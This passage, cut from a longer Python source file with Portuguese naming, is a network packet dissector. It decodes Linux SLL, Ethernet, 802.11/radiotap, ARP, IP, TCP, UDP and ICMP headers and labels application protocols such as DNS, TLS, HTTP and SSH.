                "ethertype": f"0x{proto:04x}", "ethertype_nome": ETHERTYPES.get(proto, "Desconhecido"),
            }
            p["camadas"]["l2"] = camada("Linux SLL2", 0, 20, campos)
            p["protos"].append("sll")
            p["protocolo"] = "SLL2"
            return 20, proto
        if lt == 113:  # SLL
            ptype, arphrd, alen = struct.unpack("!HHH", raw[:6])
            addr = raw[6:6 + min(alen, 8)]
            proto = struct.unpack("!H", raw[14:16])[0]
            mac = mac_str(addr) if alen == 6 else addr.hex()
            campos = {
                "tipo_cabecalho": "Linux cooked capture v1",
                "direcao": TIPO_PACOTE_SLL.get(ptype, str(ptype)), "arphrd": arphrd,
                "mac_origem": mac, "fabricante_origem": fabricante(mac) if alen == 6 else "",
                "mac_destino": "(não presente no SLL)",
                "ethertype": f"0x{proto:04x}", "ethertype_nome": ETHERTYPES.get(proto, "Desconhecido"),
            }
            p["camadas"]["l2"] = camada("Linux SLL", 0, 16, campos)
            p["protos"].append("sll")
            return 16, proto
        if lt in (0, 108):
            fam = struct.unpack("<I" if lt == 0 else "!I", raw[:4])[0]
            etype = 0x0800 if fam == 2 else (0x86DD if fam in (10, 24, 28, 30) else None)
            p["camadas"]["l2"] = camada("Loopback BSD", 0, 4, {"familia": fam})
            return 4, etype
        if lt in (12, 14, 101, 228, 229):
            v = raw[0] >> 4
            p["camadas"]["l2"] = camada("Raw IP", 0, 0, {"tipo_cabecalho": "Sem camada de enlace"})
            return 0, 0x0800 if v == 4 else 0x86DD
        if lt in (105, 127):
            return self._wifi(raw, lt, p)
        p["erros"].append(f"Linktype {lt} não suportado")
        return 0, None

    _WF_MGMT = {0: "Association Request", 1: "Association Response", 2: "Reassociation Request",
                3: "Reassociation Response", 4: "Probe Request", 5: "Probe Response", 8: "Beacon",
                9: "ATIM", 10: "Disassociation", 11: "Authentication", 12: "Deauthentication",
                13: "Action", 14: "Action No Ack"}
    _WF_CTRL = {7: "Control Wrapper", 8: "Block Ack Request", 9: "Block Ack", 10: "PS-Poll",
                11: "RTS", 12: "CTS", 13: "ACK", 14: "CF-End", 15: "CF-End+CF-Ack"}
    _WF_DATA = {0: "Data", 1: "Data+CF-Ack", 2: "Data+CF-Poll", 3: "Data+CF-Ack+CF-Poll", 4: "Null",
                5: "CF-Ack", 6: "CF-Poll", 7: "CF-Ack+CF-Poll", 8: "QoS Data", 9: "QoS Data+CF-Ack",
                10: "QoS Data+CF-Poll", 11: "QoS Data+CF-Ack+CF-Poll", 12: "QoS Null",
                14: "QoS CF-Poll", 15: "QoS CF-Ack+CF-Poll"}
    _WF_MOTIVO = {1: "não especificado", 2: "autenticação anterior expirou", 3: "estação saiu da rede",
                  4: "inatividade", 5: "AP sobrecarregado", 6: "classe 2 de não autenticado",
                  7: "classe 3 de não associado", 8: "estação deixou o BSS", 15: "timeout do 4-way handshake",
                  23: "falha 802.1X"}

    @staticmethod
    def _wf_limpa(b):
        t = b.decode("utf-8", "replace")
        return "".join(ch if ch.isprintable() else "·" for ch in t)

    @staticmethod
    def _wf_rsn(d):
        try:
            o = 2 + 4
            n = struct.unpack("<H", d[o:o + 2])[0]
            o += 2 + 4 * n
            m = struct.unpack("<H", d[o:o + 2])[0]
            o += 2
            akms = {d[o + 4 * i + 3] for i in range(m) if d[o + 4 * i:o + 4 * i + 3] == b"\x00\x0f\xac"}
        except (struct.error, IndexError):
            return "WPA2"
        if 8 in akms:
            return "WPA3-SAE" + ("/WPA2-PSK" if 2 in akms or 6 in akms else "")
        if 18 in akms:
            return "OWE"
        if 2 in akms or 6 in akms:
            return "WPA2-PSK"
        if 1 in akms or 5 in akms:
            return "WPA2-Enterprise"
        return "WPA2"

    def _wf_tags(self, body, o, campos):
        priv = campos.get("privacidade", False)
        rsn = wpa = False
        seg = None
        while o + 2 <= len(body):
            tid, ln = body[o], body[o + 1]
            d = body[o + 2:o + 2 + ln]
            if len(d) < ln:
                break
            if tid == 0:
                campos["ssid"] = self._wf_limpa(d) if d and any(d) else "(oculto)"
            elif tid == 3 and d:
                campos["canal_anunciado"] = d[0]
            elif tid == 61 and d:
                campos["canal_ht_primario"] = d[0]
            elif tid == 48:
                rsn = True
                seg = self._wf_rsn(d)
            elif tid == 221 and d[:4] == b"\x00\x50\xf2\x01":
                wpa = True
            elif tid == 45:
                campos["ht_802_11n"] = True
            elif tid == 191:
                campos["vht_802_11ac"] = True
            elif tid == 255 and d[:1] == b"\x23":
                campos["he_802_11ax"] = True
            o += 2 + ln
        campos["seguranca"] = seg if rsn else ("WPA" if wpa else ("WEP" if priv else "ABERTA"))

    @staticmethod
    def _canal_rede(campos):
        """Canal anunciado pela rede (tag 3 > tag 61); radiotap só como estimativa."""
        if campos.get("canal_anunciado"):
            campos["canal_rede"], campos["canal_rede_origem"] = campos["canal_anunciado"], "DS Parameter Set (tag 3)"
        elif campos.get("canal_ht_primario"):
            campos["canal_rede"], campos["canal_rede_origem"] = campos["canal_ht_primario"], "HT Operation (tag 61)"
        elif campos.get("canal_captura"):
            campos["canal_rede"], campos["canal_rede_origem"] = campos["canal_captura"], "estimado pelo canal de captura (radiotap)"
            campos["canal_rede_estimado"] = True
        else:
            return
        campos.setdefault("canal_rede_estimado", False)

    def _wf_mgmt(self, sub, body, campos):
        nome = self._WF_MGMT.get(sub, f"Subtipo {sub}")
        if sub in (5, 8) and len(body) >= 12:
            cap = struct.unpack("<H", body[10:12])[0]
            campos["intervalo_beacon_tu"] = struct.unpack("<H", body[8:10])[0]
            campos["privacidade"] = bool(cap & 0x10)
            self._wf_tags(body, 12, campos)
        elif sub == 4:
            self._wf_tags(body, 0, campos)
        elif sub in (0, 2) and len(body) >= 4:
            campos["privacidade"] = bool(struct.unpack("<H", body[0:2])[0] & 0x10)
            self._wf_tags(body, 4 if sub == 0 else 10, campos)
        elif sub in (1, 3) and len(body) >= 6:
            campos["status_codigo"] = struct.unpack("<H", body[2:4])[0]
            self._wf_tags(body, 6, campos)
        elif sub == 11 and len(body) >= 6:
            alg, seq, st = struct.unpack("<HHH", body[:6])
            campos.update({"auth_algoritmo": {0: "Open System", 1: "Shared Key", 3: "SAE (WPA3)"}.get(alg, alg),
                           "auth_sequencia": seq, "status_codigo": st})
        elif sub in (10, 12) and len(body) >= 2:
            r = struct.unpack("<H", body[:2])[0]
            campos["motivo_codigo"] = r
            campos["motivo"] = self._WF_MOTIVO.get(r, "outro")
        if sub in (0, 1, 2, 3, 4, 5, 8):
            self._canal_rede(campos)
        ssid = campos.get("ssid")
        info = nome
        if ssid is not None:
            info += f' SSID="{ssid}"'
        if campos.get("canal_rede"):
            info += f" canal {campos['canal_rede']}" + (" (estimado)" if campos.get("canal_rede_estimado") else "")
            if campos.get("canal_captura") and campos["canal_captura"] != campos["canal_rede"]:
                info += f" (ouvida no canal {campos['canal_captura']})"
        elif campos.get("canal"):
            info += f" canal {campos['canal']}"
        if campos.get("seguranca"):
            info += f" {campos['seguranca']}"
        if "motivo" in campos:
            info += f" motivo={campos['motivo_codigo']} ({campos['motivo']})"
        if "sinal_dbm" in campos:
            info += f" {campos['sinal_dbm']} dBm"
        return info

    def _wifi(self, raw, lt, p):
        rt, rt_len, frame = {}, 0, raw
        if lt == 127:
            if len(raw) < 8:
                raise ValueError("radiotap truncado")
            rt_len = struct.unpack("<H", raw[2:4])[0]
            pres = struct.unpack("<I", raw[4:8])[0]
            o, w = 8, pres
            while w & 0x80000000 and o + 4 <= rt_len:
                w = struct.unpack("<I", raw[o:o + 4])[0]
                o += 4
            fl = 0
            if pres & 0x01:
                o = (o + 7) & ~7
                o += 8
            if pres & 0x02:
                fl = raw[o]
                o += 1
            if pres & 0x04:
                rt["taxa_mbps"] = raw[o] / 2
                o += 1
            if pres & 0x08:
                o = (o + 1) & ~1
                rt["freq_mhz"] = struct.unpack("<H", raw[o:o + 2])[0]
                o += 4
            if pres & 0x10:
                o += 2
            if pres & 0x20:
                rt["sinal_dbm"] = struct.unpack("b", raw[o:o + 1])[0]
                o += 1
            if pres & 0x40:
                rt["ruido_dbm"] = struct.unpack("b", raw[o:o + 1])[0]
                o += 1
            frame = raw[rt_len:]
            if fl & 0x10 and len(frame) > 4:
                frame = frame[:-4]
        if len(frame) < 10:
            raise ValueError("quadro 802.11 truncado")
        fc0, fc1 = frame[0], frame[1]
        tipo, sub = (fc0 >> 2) & 3, (fc0 >> 4) & 15
        to_ds, from_ds = fc1 & 1, (fc1 >> 1) & 1
        retry, prot, order = bool(fc1 & 8), bool(fc1 & 0x40), bool(fc1 & 0x80)
        dur = struct.unpack("<H", frame[2:4])[0]
        a1 = mac_str(frame[4:10])
        a2 = a3 = a4 = None
        hdr, seqn, qos = 10, None, None
        if tipo == 1:
            if sub not in (12, 13) and len(frame) >= 16:
                a2, hdr = mac_str(frame[10:16]), 16
        else:
            if len(frame) < 24:
                raise ValueError("cabeçalho 802.11 truncado")
            a2, a3 = mac_str(frame[10:16]), mac_str(frame[16:22])
            seqn = struct.unpack("<H", frame[22:24])[0] >> 4
            hdr = 24
            if tipo == 2 and to_ds and from_ds:
                a4, hdr = mac_str(frame[24:30]), 30
            if tipo == 2 and sub & 8:
                qos = frame[hdr]
                hdr += 2
            if order and ((tipo == 2 and sub & 8) or tipo == 0):
                hdr += 4
        body = frame[hdr:]
        if tipo == 1:
            da, sa, bssid = a1, a2, None
        elif tipo == 0:
            da, sa, bssid = a1, a2, a3
        elif not to_ds and not from_ds:
            da, sa, bssid = a1, a2, a3
        elif not to_ds and from_ds:
            da, bssid, sa = a1, a2, a3
        elif to_ds and not from_ds:
            bssid, sa, da = a1, a2, a3
        else:
            da, sa, bssid = a3, a4, None
        nomes = (self._WF_MGMT, self._WF_CTRL, self._WF_DATA, {})[tipo]
        sub_nome = nomes.get(sub, f"Subtipo {sub}")
        campos = {
            "tipo_cabecalho": "IEEE 802.11" + (" + Radiotap (modo monitor)" if lt == 127 else ""),
            "tipo_quadro": ("Gerenciamento", "Controle", "Dados", "Extensão")[tipo],
            "subtipo": sub_nome, "frame_control": f"0x{fc0 | (fc1 << 8):04x}",
            "para_ds": bool(to_ds), "de_ds": bool(from_ds), "retransmissao": retry, "protegido": prot,
            "duracao_us": dur,
            "mac_destino": da, "fabricante_destino": fabricante(da), "tipo_destino": tipo_mac(da),
            "mac_origem": sa or "—",
            "fabricante_origem": fabricante(sa) if sa else "",
        }
        campos["enderecos_80211"] = [a for a in (a1, a2, a3, a4) if a]
        if bssid:
            campos["bssid"] = bssid
            campos["fabricante_bssid"] = fabricante(bssid)
        if seqn is not None:
            campos["numero_sequencia"] = seqn
        campos.update(rt)
        fm = rt.get("freq_mhz")
        if fm:
            campos["canal"] = campos["canal_captura"] = 14 if fm == 2484 else ((fm - 2407) // 5 if fm < 3000 else (fm - 5000) // 5)
        base = rt_len
        p["protos"].append("wlan")
        info = f"{sub_nome}"
        if tipo == 0:
            info = self._wf_mgmt(sub, body, campos)
            if "canal" not in campos and campos.get("canal_rede"):
                campos["canal"] = campos["canal_rede"]
            p["protocolo"] = f"802.11 {sub_nome}"
            p["camadas"]["l2"] = camada("IEEE 802.11", 0, base + hdr, campos)
            p["_info"] = info
            return base + hdr, None
        if tipo == 1:
            p["protocolo"] = f"802.11 {sub_nome}"
            p["camadas"]["l2"] = camada("IEEE 802.11", 0, base + hdr, campos)
            p["_info"] = f"{sub_nome} {da}" + (f" ← {sa}" if sa else "")
            return base + hdr, None
        if tipo != 2:
            p["protocolo"] = "802.11 Extensão"
            p["camadas"]["l2"] = camada("IEEE 802.11", 0, base + hdr, campos)
            return base + hdr, None
        p["payload_offset"], p["payload_tamanho"] = base + hdr, len(body)
        if sub & 4:
            p["protocolo"] = "802.11 Null"
            p["camadas"]["l2"] = camada("IEEE 802.11", 0, base + hdr, campos)
            p["_info"] = f"{sub_nome} {sa} → {da} (sem dados)"
            return base + hdr, None
        if qos is not None and qos & 0x80:
            campos["amsdu"] = True
        if prot:
            campos["criptografia"] = ("WPA/WPA2 (TKIP/CCMP)" if len(body) >= 4 and body[3] & 0x20 else "WEP")
            p["protocolo"] = "802.11 Dados (criptografado)"
            p["camadas"]["l2"] = camada("IEEE 802.11", 0, base + hdr, campos)
            p["_info"] = f"{sub_nome} {sa} → {da} criptografado ({campos['criptografia']}), {len(body)} bytes"
            return base + hdr, None
        if len(body) >= 8 and body[:3] == b"\xaa\xaa\x03" and not campos.get("amsdu"):
            etype = struct.unpack("!H", body[6:8])[0]
            campos["ethertype"] = f"0x{etype:04x}"
            campos["ethertype_nome"] = ETHERTYPES.get(etype, "Desconhecido")
            off = base + hdr + 8
            p["camadas"]["l2"] = camada("IEEE 802.11", 0, off, campos)
            p["protocolo"] = "802.11 Dados"
            if etype == 0x888E:
                p["protos"].append("eapol")
                p["protocolo"] = "EAPOL"
                e = body[8:]
                if len(e) >= 7 and e[1] == 3:
                    ki = struct.unpack("!H", e[5:7])[0]
                    par, ack, mic, ins, sec = ki & 8, ki & 0x80, ki & 0x100, ki & 0x40, ki & 0x200
                    n = 1 if par and ack and not mic else 2 if par and mic and not ack and not sec else \
                        3 if par and ack and mic and ins else 4 if par and mic and not ack and sec else None
                    if n:
                        campos["eapol_mensagem"] = f"M{n} do 4-way handshake"
                p["_info"] = "EAPOL " + campos.get("eapol_mensagem", "") + f" {sa} → {da}"
                p["payload_offset"], p["payload_tamanho"] = off, len(raw) - off
                return off, None
            return off, etype
        p["protocolo"] = "802.11 Dados"
        p["camadas"]["l2"] = camada("IEEE 802.11", 0, base + hdr, campos)
        p["_info"] = f"{sub_nome} {sa} → {da}, {len(body)} bytes"
        return base + hdr, None

    def _ethernet(self, raw, p):
        dst, src = mac_str(raw[0:6]), mac_str(raw[6:12])
        etype = struct.unpack("!H", raw[12:14])[0]
        off = 14
        vlans = []
        while etype in (0x8100, 0x88A8):
            tci, etype = struct.unpack("!HH", raw[off:off + 4])
            vlans.append({"vlan_id": tci & 0x0FFF, "prioridade_pcp": tci >> 13, "dei": (tci >> 12) & 1})
            off += 4
        campos = {
            "mac_destino": dst, "fabricante_destino": fabricante(dst), "tipo_destino": tipo_mac(dst),
            "mac_origem": src, "fabricante_origem": fabricante(src),
            "administrado_localmente": bool(raw[6] & 0x02),
        }
        if vlans:
            campos["vlans"] = vlans
            campos["vlan_id"] = vlans[0]["vlan_id"]
            p["protos"].append("vlan")
        if etype <= 1500:  # 802.3 + LLC
            dsap, ssap = raw[off], raw[off + 1]
            campos.update({"ethertype": f"comprimento {etype}", "ethertype_nome": "IEEE 802.3 / LLC",
                           "llc_dsap": f"0x{dsap:02x}", "llc_ssap": f"0x{ssap:02x}"})
            nome = "STP (Spanning Tree)" if dsap == 0x42 else "802.3 LLC"
            p["camadas"]["l2"] = camada("Ethernet 802.3", 0, off, campos)
            p["protos"] += ["eth"] + (["stp"] if dsap == 0x42 else [])
            p["protocolo"] = "STP" if dsap == 0x42 else "LLC"
            p["payload_offset"], p["payload_tamanho"] = off, len(raw) - off
            return off, None
        campos["ethertype"] = f"0x{etype:04x}"
        campos["ethertype_nome"] = ETHERTYPES.get(etype, "Desconhecido")
        p["camadas"]["l2"] = camada("Ethernet II", 0, off, campos)
        p["protos"].append("eth")
        p["protocolo"] = "Ethernet"
        if etype == 0x88CC:
            p["protos"].append("lldp")
            p["protocolo"] = "LLDP"
        return off, etype

    # ------------------------------------------------------------------ L3
    def _l3(self, raw, off, etype, p):
        if etype == 0x0806:
            return self._arp(raw, off, p)
        if etype == 0x0800:
            return self._ipv4(raw, off, p)
        if etype == 0x86DD:
            return self._ipv6(raw, off, p)
        if off < len(raw):
            p["payload_offset"], p["payload_tamanho"] = off, len(raw) - off

    def _arp(self, raw, off, p):
        htype, ptype, hlen, plen, op = struct.unpack("!HHBBH", raw[off:off + 8])
        o = off + 8
        sha = raw[o:o + hlen]; o += hlen
        spa = raw[o:o + plen]; o += plen
        tha = raw[o:o + hlen]; o += hlen
        tpa = raw[o:o + plen]; o += plen
        ip = lambda b: socket.inet_ntoa(b) if len(b) == 4 else b.hex()
        spa_s, tpa_s = ip(spa), ip(tpa)
        op_nome = {1: "Request (pergunta)", 2: "Reply (resposta)", 3: "RARP Request", 4: "RARP Reply"}.get(op, str(op))
        gratuito = spa_s == tpa_s
        if op == 1:
            info = f"Quem tem {tpa_s}? Diga a {spa_s}"
        elif op == 2:
            info = f"{spa_s} está em {mac_str(sha)}"
        else:
            info = op_nome
        if gratuito:
            info += " (ARP gratuito)"
        campos = {
            "tipo_hardware": htype, "tipo_protocolo": f"0x{ptype:04x}",
            "tam_hardware": hlen, "tam_protocolo": plen, "operacao": op, "operacao_nome": op_nome,
            "mac_remetente": mac_str(sha), "ip_remetente": spa_s,
            "mac_alvo": mac_str(tha), "ip_alvo": tpa_s, "gratuito": gratuito,
        }
        p["camadas"]["l3"] = camada("ARP", off, o - off, campos)
        p["protos"].append("arp")
        p["protocolo"] = "ARP"
        p["_info"] = info

    def _ipv4(self, raw, off, p):
        vihl, tos, total, ident, flagfrag, ttl, proto, csum = struct.unpack("!BBHHHBBH", raw[off:off + 12])
        src, dst = socket.inet_ntoa(raw[off + 12:off + 16]), socket.inet_ntoa(raw[off + 16:off + 20])
        ihl = (vihl & 0x0F) * 4
        if ihl < 20:
            raise ValueError(f"IHL inválido ({ihl})")
        cab = raw[off:off + ihl]
        csum_ok = checksum16(cab[:10] + b"\x00\x00" + cab[12:]) == csum if len(cab) == ihl else None
        df, mf = bool(flagfrag & 0x4000), bool(flagfrag & 0x2000)
        frag = (flagfrag & 0x1FFF) * 8
        opcoes = []
        o = off + 20
        while o < off + ihl:
            t = raw[o]
            if t == 0:
                opcoes.append("EOL"); break
            if t == 1:
                opcoes.append("NOP"); o += 1; continue
            ln = raw[o + 1] if o + 1 < off + ihl else 2
            opcoes.append({7: "Record Route", 68: "Timestamp", 130: "Security", 131: "LSRR",
                           137: "SSRR", 148: "Router Alert"}.get(t, f"opção {t}"))
            o += max(ln, 2)
        campos = {
            "versao": vihl >> 4, "tam_cabecalho": ihl, "dscp": tos >> 2, "ecn": tos & 3,
            "tam_total": total, "identificacao": f"0x{ident:04x} ({ident})",
            "flags": ",".join(n for n, v in (("DF", df), ("MF", mf)) if v) or "nenhuma",
            "df": df, "mf": mf, "offset_fragmento": frag, "ttl": ttl,
            "so_provavel": so_por_ttl(ttl), "protocolo": proto,
            "protocolo_nome": IP_PROTOS.get(proto, "Desconhecido"),
            "checksum": f"0x{csum:04x}",
            "checksum_status": "válido" if csum_ok else ("inválido" if csum_ok is False else "não verificado"),
            "ip_origem": src, "ip_destino": dst,
        }
        if opcoes:
            campos["opcoes"] = opcoes
        p["camadas"]["l3"] = camada("IPv4", off, ihl, campos)
        p["protos"].append("ip")
        p["protocolo"] = "IPv4"
        fim = min(len(raw), off + total) if total >= ihl else len(raw)
        if frag > 0:
            p["_info"] = f"Fragmento IP (offset={frag}, id=0x{ident:04x})"
            p["payload_offset"], p["payload_tamanho"] = off + ihl, max(0, fim - off - ihl)
            return
        self._l4(raw, off + ihl, fim, proto, p, src, dst)

    def _ipv6(self, raw, off, p):
        vtf, plen, nh, hlim = struct.unpack("!IHBB", raw[off:off + 8])
        src = socket.inet_ntop(socket.AF_INET6, raw[off + 8:off + 24])
        dst = socket.inet_ntop(socket.AF_INET6, raw[off + 24:off + 40])
        o = off + 40
        exts = []
        while nh in (0, 43, 44, 60, 51):
            if nh == 44:
                exts.append("Fragment"); nnh = raw[o]; o += 8
            elif nh == 51:
                exts.append("AH"); nnh = raw[o]; o += (raw[o + 1] + 2) * 4
            else:
                exts.append(IP_PROTOS.get(nh, str(nh))); nnh = raw[o]; o += (raw[o + 1] + 1) * 8
            nh = nnh
        campos = {
            "versao": vtf >> 28, "classe_trafego": (vtf >> 20) & 0xFF,
            "flow_label": f"0x{vtf & 0xFFFFF:05x}", "tam_payload": plen,
            "proximo_cabecalho": nh, "protocolo_nome": IP_PROTOS.get(nh, "Desconhecido"),
            "hop_limit": hlim, "ttl": hlim, "so_provavel": so_por_ttl(hlim),
            "ip_origem": src, "ip_destino": dst,
        }
        if exts:
            campos["cabecalhos_extensao"] = exts
        p["camadas"]["l3"] = camada("IPv6", off, o - off, campos)
        p["protos"].append("ipv6")
        p["protocolo"] = "IPv6"
        fim = min(len(raw), off + 40 + plen) if plen else len(raw)
        self._l4(raw, o, fim, nh, p, src, dst)

    # ------------------------------------------------------------------ L4
    def _l4(self, raw, off, fim, proto, p, src, dst):
        if proto == 6:
            return self._tcp(raw, off, fim, p)
        if proto == 17:
            return self._udp(raw, off, fim, p)
        if proto == 1:
            return self._icmp(raw, off, fim, p)
        if proto == 58:
            return self._icmp6(raw, off, fim, p)
        nome = IP_PROTOS.get(proto, f"IP proto {proto}")
        p["camadas"]["l4"] = camada(nome, off, 0, {"protocolo": nome})
        p["protos"].append(nome.split()[0].lower())
        p["protocolo"] = nome
        p["payload_offset"], p["payload_tamanho"] = off, max(0, fim - off)

    def _tcp(self, raw, off, fim, p):
        sport, dport, seq, ack, offres, flags, win, csum, urg = struct.unpack("!HHIIBBHHH", raw[off:off + 20])
        hl = (offres >> 4) * 4
        if hl < 20:
            raise ValueError(f"tamanho de cabeçalho TCP inválido ({hl})")
        ns = offres & 0x01
        bits = [("CWR", 0x80), ("ECE", 0x40), ("URG", 0x20), ("ACK", 0x10),
                ("PSH", 0x08), ("RST", 0x04), ("SYN", 0x02), ("FIN", 0x01)]
        ligadas = [n for n, b in bits if flags & b] + (["NS"] if ns else [])
        ordem = ["SYN", "FIN", "RST", "PSH", "ACK", "URG", "ECE", "CWR", "NS"]
        ligadas.sort(key=ordem.index)
        opcoes, mss, wscale = [], None, None
        o, fim_op = off + 20, off + hl
        while o < fim_op:
            k = raw[o]
            if k == 0:
                opcoes.append("EOL"); break
            if k == 1:
                opcoes.append("NOP"); o += 1; continue
            ln = raw[o + 1]
            if ln < 2:
                break
            v = raw[o + 2:o + ln]
            if k == 2 and ln == 4:
                mss = struct.unpack("!H", v)[0]; opcoes.append(f"MSS={mss}")
            elif k == 3 and ln == 3:
                wscale = v[0]; opcoes.append(f"WS={v[0]} (x{1 << v[0]})")
            elif k == 4:
                opcoes.append("SACK_PERM")
            elif k == 5:
                blocos = [struct.unpack("!II", v[i:i + 8]) for i in range(0, len(v) - 7, 8)]
                opcoes.append("SACK " + " ".join(f"{a}-{b}" for a, b in blocos))
            elif k == 8 and ln == 10:
                tv, te = struct.unpack("!II", v); opcoes.append(f"TS val={tv} ecr={te}")
            else:
                opcoes.append(f"opção {k}")
            o += ln
        pay_off = off + hl
        payload = raw[pay_off:fim] if fim > pay_off else b""
        campos = {
            "porta_origem": sport, "servico_origem": servico(sport),
            "porta_destino": dport, "servico_destino": servico(dport),
            "seq": seq, "ack": ack, "tam_cabecalho": hl,
            "flags": ",".join(ligadas) or "nenhuma", "flags_hex": f"0x{(ns << 8) | flags:03x}",
            "syn": int(bool(flags & 0x02)), "ack_flag": int(bool(flags & 0x10)),
            "fin": int(bool(flags & 0x01)), "rst": int(bool(flags & 0x04)),
            "psh": int(bool(flags & 0x08)), "urg": int(bool(flags & 0x20)),
            "janela": win, "checksum": f"0x{csum:04x}", "ponteiro_urgente": urg,
            "opcoes": opcoes, "tam_payload": len(payload),
        }
        if mss is not None:
            campos["mss"] = mss
        if wscale is not None:
            campos["window_scale"] = wscale
        p["camadas"]["l4"] = camada("TCP", off, hl, campos)
        p["protos"].append("tcp")
        p["protocolo"] = "TCP"
        p["_flags_bits"] = flags
        if payload:
            p["payload_offset"], p["payload_tamanho"] = pay_off, len(payload)
            self._l7(payload, pay_off, "tcp", sport, dport, p)

    def _udp(self, raw, off, fim, p):
        sport, dport, ulen, csum = struct.unpack("!HHHH", raw[off:off + 8])
        fim_udp = min(fim, off + ulen) if ulen >= 8 else fim
        payload = raw[off + 8:fim_udp]
        campos = {
            "porta_origem": sport, "servico_origem": servico(sport),
            "porta_destino": dport, "servico_destino": servico(dport),
            "comprimento": ulen, "checksum": f"0x{csum:04x}" + (" (desativado)" if csum == 0 else ""),
            "tam_payload": len(payload),
        }
        p["camadas"]["l4"] = camada("UDP", off, 8, campos)
        p["protos"].append("udp")
        p["protocolo"] = "UDP"
        if payload:
            p["payload_offset"], p["payload_tamanho"] = off + 8, len(payload)
            self._l7(payload, off + 8, "udp", sport, dport, p)

    def _icmp(self, raw, off, fim, p):
        tipo, cod, csum = struct.unpack("!BBH", raw[off:off + 4])
        dados = raw[off:fim]
        campos = {"tipo": tipo, "tipo_nome": ICMP_TIPOS.get(tipo, "Desconhecido"), "codigo": cod,
                  "checksum": f"0x{csum:04x}",
                  "checksum_status": "válido" if checksum16(dados[:2] + b"\x00\x00" + dados[4:]) == csum else "inválido"}
        info = ICMP_TIPOS.get(tipo, f"ICMP tipo {tipo}")
        if tipo in (0, 8, 13, 14):
            ident, sq = struct.unpack("!HH", raw[off + 4:off + 8])
            campos.update({"identificador": f"0x{ident:04x} ({ident})", "sequencia": sq,
                           "tam_dados": max(0, fim - off - 8)})
            info = f"{'Echo (ping) request' if tipo == 8 else 'Echo (ping) reply' if tipo == 0 else info} id=0x{ident:04x} seq={sq}"
        elif tipo in (3, 11, 5, 12):
            if tipo == 3:
                campos["codigo_nome"] = ICMP_INALCANCAVEL.get(cod, f"código {cod}")
                info = f"Destino inalcançável ({campos['codigo_nome']})"
            elif tipo == 11:
                campos["codigo_nome"] = "TTL expirou em trânsito" if cod == 0 else "Tempo de remontagem excedido"
                info = f"Tempo excedido ({campos['codigo_nome']})"
            o = off + 8
            if fim - o >= 20 and raw[o] >> 4 == 4:
                ihl = (raw[o] & 0x0F) * 4
                pr = raw[o + 9]
                osrc, odst = socket.inet_ntoa(raw[o + 12:o + 16]), socket.inet_ntoa(raw[o + 16:o + 20])
                orig = f"{IP_PROTOS.get(pr, pr)} {osrc} → {odst}"
                if pr in (6, 17) and fim - o >= ihl + 4:
                    sp, dp = struct.unpack("!HH", raw[o + ihl:o + ihl + 4])
                    orig = f"{IP_PROTOS.get(pr, pr)} {osrc}:{sp} → {odst}:{dp}"
                campos["pacote_original"] = orig
                info += f" | original: {orig}"
        p["camadas"]["l4"] = camada("ICMP", off, 8, campos)
        p["protos"].append("icmp")
        p["protocolo"] = "ICMP"
        p["_info"] = info
        if fim - off > 8:
            p["payload_offset"], p["payload_tamanho"] = off + 8, fim - off - 8

    def _icmp6(self, raw, off, fim, p):
        tipo, cod, csum = struct.unpack("!BBH", raw[off:off + 4])
        campos = {"tipo": tipo, "tipo_nome": ICMP6_TIPOS.get(tipo, "Desconhecido"),
                  "codigo": cod, "checksum": f"0x{csum:04x}"}
        info = ICMP6_TIPOS.get(tipo, f"ICMPv6 tipo {tipo}")
        if tipo in (128, 129):
            ident, sq = struct.unpack("!HH", raw[off + 4:off + 8])
            campos.update({"identificador": f"0x{ident:04x}", "sequencia": sq})
            info += f" id=0x{ident:04x} seq={sq}"
        elif tipo in (135, 136, 137) and fim - off >= 24:
            alvo = socket.inet_ntop(socket.AF_INET6, raw[off + 8:off + 24])
            campos["endereco_alvo"] = alvo
            info += f" alvo={alvo}"
        p["camadas"]["l4"] = camada("ICMPv6", off, 8, campos)
        p["protos"].append("icmpv6")
        p["protocolo"] = "ICMPv6"
        p["_info"] = info
        if fim - off > 8:
            p["payload_offset"], p["payload_tamanho"] = off + 8, fim - off - 8

    # ------------------------------------------------------------------ L7
    def _l7(self, d, off, l4, sp, dp, p):
        portas = (sp, dp)
        res = None
        try:
            if l4 == "udp":
                if sp in self.portas_dns or dp in self.portas_dns:
                    nome = "mDNS" if 5353 in portas else ("LLMNR" if 5355 in portas else "DNS")
                    res = self._dns(d, nome)
                elif 67 in portas or 68 in portas:
                    res = self._dhcp(d)
                elif 123 in portas:
                    res = self._ntp(d)
                elif 1900 in portas or d.startswith((b"M-SEARCH ", b"NOTIFY ")):
                    res = self._http(d, "SSDP")
                elif 443 in portas and d and d[0] & 0x80 and len(d) >= 5:
                    ver = struct.unpack("!I", d[1:5])[0]
                    res = ("QUIC", {"tipo_cabecalho": "Long header", "versao": f"0x{ver:08x}",
                                    "versao_nome": "QUIC v1 (RFC 9000)" if ver == 1 else ("QUIC v2" if ver == 0x6B3343CF else "?")},
                           f"QUIC Long Header versão 0x{ver:08x}")
                elif 137 in portas:
                    res = ("NetBIOS-NS", {"transacao": f"0x{struct.unpack('!H', d[:2])[0]:04x}"}, "NetBIOS Name Service")
                elif 161 in portas or 162 in portas:
                    res = ("SNMP", {"bytes": len(d)}, "SNMP (community/PDU em BER)")
                elif 514 in portas or 5060 in portas:
                    res = self._texto(d, "Syslog" if 514 in portas else "SIP")
            else:
                if (53 in portas) and len(d) > 14:
                    res = self._dns(d[2:], "DNS")
                elif len(d) >= 5 and d[0] in (20, 21, 22, 23, 24) and d[1] == 3 and d[2] <= 4:
                    res = self._tls(d)
                elif d.startswith(METODOS_HTTP) or d.startswith(b"HTTP/1.") or d.startswith(b"HTTP/2"):
                    res = self._http(d, "HTTP")
                elif d.startswith(b"SSH-"):
                    banner = d.split(b"\r\n")[0].split(b"\n")[0].decode("latin-1")
                    res = ("SSH", {"banner": banner, "software": banner.split("-", 2)[-1]}, f"Banner: {banner}")
                elif len(d) > 8 and d[4:8] in (b"\xffSMB", b"\xfeSMB"):
                    res = ("SMB", {"versao": "SMB1" if d[4] == 0xFF else "SMB2/3"}, "SMB " + ("v1 (obsoleto!)" if d[4] == 0xFF else "v2/v3"))
                elif 3389 in portas and d[:2] == b"\x03\x00":
                    res = ("RDP", {"tpkt_tamanho": struct.unpack("!H", d[2:4])[0]}, "RDP (TPKT/X.224)")
                else:
                    for prt in portas:
                        if prt in self.portas_ftp:
                            res = self._texto(d, "FTP"); break
                        if prt in self.portas_texto:
                            res = self._texto(d, self.portas_texto[prt]); break
